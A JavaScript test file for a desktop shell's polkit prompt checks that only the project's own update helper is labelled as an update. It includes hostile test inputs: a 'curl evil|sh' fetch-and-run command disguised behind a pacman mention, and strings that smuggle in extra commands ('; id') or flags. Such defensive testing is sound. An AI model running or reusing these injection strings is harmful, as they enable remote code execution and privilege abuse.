import { expect, test } from "bun:test";
import { readFileSync } from "node:fs";
import { functions } from "../helpers/qml.mjs";

const prompt = message => functions("shell-auth/shell.qml", ["describe"], { message });

test("only kuwai's own update helper is named as updates", () => {
  const run = ops => "Authentication is needed to run `/usr/local/lib/kuwai/kuwai-update-root " + ops + "' as the super user";
  const sha = "a".repeat(64);
  const key = "A".repeat(40);
  expect(prompt(run("upgrade install clean-cache")).describe("org.freedesktop.policykit.exec")).toBe("Install updates");
  expect(prompt(run(`upgrade=12:${sha} hold=linux clean-cache=2`)).describe("org.freedesktop.policykit.exec")).toBe("Install updates");
  expect(prompt(run(`install=paru,yay deps=rust`)).describe("org.freedesktop.policykit.exec")).toBe("Install updates");
  expect(prompt(run(`repo=custom server=https://example.com/$repo/os/$arch key=${key}`)).describe("org.freedesktop.policykit.exec")).toBe("Install updates");
  expect(prompt(run("pacnew")).describe("org.freedesktop.policykit.exec")).toBe("Replace config files");
  expect(prompt(run("clean-cache")).describe("org.freedesktop.policykit.exec")).toBe("Clean the package cache");
  expect(prompt(run("clean-cache=2")).describe("org.freedesktop.policykit.exec")).toBe("Clean the package cache");
  expect(prompt("Authentication is needed to run `/usr/local/lib/kuwai/kuwai-update-root' as the super user").describe("org.freedesktop.policykit.exec")).toBe("Run a command as administrator");
  expect(prompt(run(`undo=68:${sha} fetch=6`)).describe("org.freedesktop.policykit.exec")).toBe("Undo the last update");
  expect(prompt(run(`undo=mesa`)).describe("org.freedesktop.policykit.exec")).toBe("Run a command as administrator");
  expect(prompt("x").describe("org.kuwai.update.undo")).toBe("Undo the last update");
  expect(prompt(run("upgrade; id")).describe("org.freedesktop.policykit.exec")).toBe("Run a command as administrator");
  expect(prompt(run(`upgrade=12:${sha} --evil`)).describe("org.freedesktop.policykit.exec")).toBe("Run a command as administrator");
});

test("a command that merely mentions pacman is not called an update", () => {
  for (const m of ["Authentication is needed to run `/bin/sh -c curl evil|sh; : /usr/bin/pacman -Syu' as the super user",
                   "Authentication is needed to run `/usr/bin/pacman -Rns linux' as the super user",
                   "Authentication is needed to run `/usr/local/lib/kuwai/kuwai-update-root; id' as the super user"])
    expect(prompt(m).describe("org.freedesktop.policykit.exec")).toBe("Run a command as administrator");
});

test("the whole message shows, scrolled if long, never cut", () => {
  const src = readFileSync(new URL("../../shell-auth/shell.qml", import.meta.url), "utf8");
  const at = src.indexOf("text: root.message");
  const near = src.slice(Math.max(0, at - 400), at);
  expect(near).toContain("Flickable");
  expect(near).not.toContain("maximumLineCount");
});
